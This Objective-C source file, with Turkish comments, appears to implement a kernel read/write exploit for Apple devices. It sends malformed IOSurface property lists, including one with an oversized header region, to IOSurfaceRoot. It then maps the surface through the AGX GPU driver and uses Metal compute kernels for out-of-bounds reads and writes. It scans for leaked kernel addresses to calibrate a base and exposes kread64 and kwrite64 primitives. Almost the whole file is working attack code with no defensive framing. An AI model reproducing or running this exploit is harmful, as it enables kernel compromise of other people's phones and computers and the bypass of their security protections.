#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#include <string.h>
#include "kernel_rw.h"
#include "PanicPrevention.h"

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;
static id<MTLComputePipelineState> gWr64Pso = nil;
static uint64_t gAgxVa = 0;      // Kalibre edilmiş KVA tabanı (veya ham GPUVA)
static uint64_t gRawGpuVa = 0;   // Ham GPU sanal adresi (ör. 0x150000000)
static uint64_t gAgxSpan = 0;

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>\n";
}

static NSArray<NSString *> *f1_xml_profiles(void) {
    NSString *p0 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
           "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
           "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
           "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
           "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
           "</dict></array></dict></plist>\n";

    NSString *p1 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>256</integer>"
           "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
           "<key>IOSurfacePlaneCompressionType</key><integer>2</integer>"
           "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
           "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>4096</integer>"
           "</dict></array></dict></plist>\n";

    NSString *p2 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>256</integer>"
           "<key>IOSurfacePlaneSize</key><integer>16384</integer>"
           "</dict></array></dict></plist>\n";

    NSString *p3 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>128</integer>"
           "<key>IOSurfaceHeight</key><integer>128</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "</dict></plist>\n";

    return @[p0, p1, p2, p3];
}

static uint32_t create_surface(io_connect_t conn, NSString *xml, kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(void) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "AGXAcceleratorG14P"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) return svc;
    }
    return 0;
}

static uint64_t agx_map(uint32_t sid, io_connect_t *out_ac, uint64_t *out_span, int *out_err) {
    *out_ac = 0;
    *out_span = 0;

    io_service_t agx = find_agx_service();
    if (!agx) {
        if (out_err) *out_err = -20;
        return 0;
    }

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) {
        if (out_err) *out_err = -21;
        return 0;
    }

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        IOServiceClose(ac);
        if (out_err) *out_err = -22;
        return 0;
    }

    *(uint32_t *)(in + 0x00) = 0x82;
    *(uint32_t *)(in + 0x34) = 0;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t ga = *(uint64_t *)(out_buf + 0x00);
    uint64_t sp = *(uint64_t *)(out_buf + 0x28);

    free(in);
    free(out_buf);

    if (kr != KERN_SUCCESS || ga == 0) {
        IOServiceClose(ac);
        if (out_err) *out_err = -23;
        return 0;
    }

    *out_ac = ac;
    *out_span = sp;
    return ga;
}

static bool create_pipeline_states(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n"
        "kernel void wr64(device ulong *buf [[buffer(0)]],\n"
        "                 constant long &delta [[buffer(1)]],\n"
        "                 constant ulong &val [[buffer(2)]]) {\n"
        "  buf[delta / 8] = val;\n"
        "}\n";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) return false;

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    id<MTLFunction> wr64Func = [lib newFunctionWithName:@"wr64"];
    if (!rd64Func || !wr64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    gWr64Pso = [gDev newComputePipelineStateWithFunction:wr64Func error:&err];
    return (gRd64Pso != nil && gWr64Pso != nil);
}

// pp_validate_kernel_address filtresine takılmadan doğrudan GPU delta okuması yapar
static uint64_t raw_gpu_read64(int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!gF1Buf || !gRd64Pso || !gQueue) return 0;

    id<MTLBuffer> out = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    id<MTLCommandBuffer> cb = [gQueue commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

    [enc setComputePipelineState:gRd64Pso];
    [enc setBuffer:gF1Buf offset:0 atIndex:0];
    [enc setBuffer:out offset:0 atIndex:1];
    [enc setBytes:&delta length:sizeof(delta) atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
    [enc endEncoding];

    [cb commit];
    [cb waitUntilCompleted];

    if (cb.status == MTLCommandBufferStatusError || !out.contents) {
        return 0;
    }

    uint64_t value = 0;
    memcpy(&value, out.contents, sizeof(value));
    if (out_ok) *out_ok = true;
    return value;
}

// Komşu GPU sayfalarından gerçek KVA (0xFFFFFF...) sızıntısı yakalar
static uint64_t calibrate_kva_from_gpu(void) {
    // 64KB buffer'ın hemen bitiminden (0x10000) başlayarak 64KB'lık güvenli OOB penceresini tara
    for (int64_t delta = 0x10000; delta < 0x20000; delta += 0x8) {
        bool ok = false;
        uint64_t val = raw_gpu_read64(delta, &ok);
        if (!ok) {
            // GPU page fault olursa taramayı güvenli şekilde kes
            NSLog(@"[kernel_rw] GPU OOB durdu (delta=0x%llx)", delta);
            break;
        }
        // PAC etiketini temizleyerek arm64 KVA kontrolü (0xFFFFFFE000000000 - 0xFFFFFFFFFFFFFFFF)
        uint64_t untagged = val | 0xFFFF000000000000ULL;
        if ((val & 0xFF00000000000000ULL) != 0 &&
            (untagged >= 0xFFFFFFE000000000ULL) &&
            (untagged < 0xFFFFFFFFFFFF0000ULL) &&
            ((untagged & 0x7ULL) == 0)) {
            NSLog(@"[kernel_rw] KVA sızıntısı bulundu! delta=0x%llx val=0x%llx (untagged=0x%llx)",
                  delta, val, untagged);
            return untagged - (uint64_t)delta;
        }
    }
    return 0;
}

uint64_t krw_get_agx_va(void) {
    return gAgxVa;
}

uint64_t krw_get_agx_span(void) {
    return gAgxSpan;
}

int krw_init(void) {
    if (gAgxVa != 0 && gF1Buf != nil) return 0;

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) return -10;

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) return -11;

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface(gConn, normal_xml(), &surfKr);
    if (!gCtrlSid) {
        krw_cleanup();
        return -12;
    }

    NSArray<NSString *> *profiles = f1_xml_profiles();
    for (NSUInteger i = 0; i < profiles.count; i++) {
        gF1Sid = create_surface(gConn, profiles[i], &surfKr);
        if (gF1Sid != 0) break;
    }

    if (!gF1Sid) {
        krw_cleanup();
        return -13;
    }

    gSurf = IOSurfaceLookup(gF1Sid);
    if (!gSurf) {
        krw_cleanup();
        return -14;
    }

    void *base = IOSurfaceGetBaseAddress(gSurf);
    size_t alloc = IOSurfaceGetAllocSize(gSurf);
    if (!base || alloc < 0x10000) {
        krw_cleanup();
        return -15;
    }

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    gF1Buf = [gDev newBufferWithBytesNoCopy:base
                                     length:0x10000
                                    options:MTLResourceStorageModeShared
                                deallocator:nil];

    if (!gDev || !gQueue || !gF1Buf || !create_pipeline_states()) {
        krw_cleanup();
        return -16;
    }

    int agxErr = -17;
    gRawGpuVa = agx_map(gF1Sid, &gAgxConn, &gAgxSpan, &agxErr);
    if (!gRawGpuVa) {
        krw_cleanup();
        return agxErr;
    }

    // GPUVA'dan KVA tabanına kalibrasyon dene
    uint64_t calibratedKva = calibrate_kva_from_gpu();
    if (calibratedKva != 0) {
        gAgxVa = calibratedKva;
    } else {
        // KVA sızıntısı henüz yakalanamadıysa ham GPUVA'yı sakla (CoreEngine bunu tespit edip raporlayacak)
        gAgxVa = gRawGpuVa;
    }

    return 0;
}

uint64_t kread64(uint64_t kaddr) {
    if (!gF1Buf || !gRd64Pso || !gQueue) return 0;
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64(delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    if (!gF1Buf || !gWr64Pso || !gRd64Pso || !gQueue) return false;
    if (!pp_validate_kernel_address(kaddr)) return false;
    if (!pp_acquire_execution_lock()) return false;

    int64_t delta = (int64_t)(kaddr - gAgxVa);

    id<MTLCommandBuffer> wb = [gQueue commandBuffer];
    id<MTLComputeCommandEncoder> we = [wb computeCommandEncoder];
    [we setComputePipelineState:gWr64Pso];
    [we setBuffer:gF1Buf offset:0 atIndex:0];
    [we setBytes:&delta length:sizeof(delta) atIndex:1];
    [we setBytes:&value length:sizeof(value) atIndex:2];
    [we dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
    [we endEncoding];
    [wb commit];
    [wb waitUntilCompleted];

    if (wb.status == MTLCommandBufferStatusError) {
        pp_release_execution_lock();
        return false;
    }

    bool ok = false;
    uint64_t back_value = raw_gpu_read64(delta, &ok);

    pp_release_execution_lock();
    return (ok && back_value == value);
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t cur64 = kread64(aligned);
    uint64_t next64 = (kaddr & 0x4ULL)
        ? ((cur64 & 0x00000000FFFFFFFFULL) | ((uint64_t)value << 32))
        : ((cur64 & 0xFFFFFFFF00000000ULL) | (uint64_t)value);
    return kwrite64(aligned, next64);
}

void krw_cleanup(void) {
    if (gSurf) {
        CFRelease(gSurf);
        gSurf = NULL;
    }
    gF1Buf = nil;
    gRd64Pso = nil;
    gWr64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxConn) {
        IOServiceClose(gAgxConn);
        gAgxConn = 0;
    }
    if (gConn) {
        IOServiceClose(gConn);
        gConn = 0;
    }
    gCtrlSid = 0;
    gF1Sid = 0;
    gAgxVa = 0;
    gRawGpuVa = 0;
    gAgxSpan = 0;
}
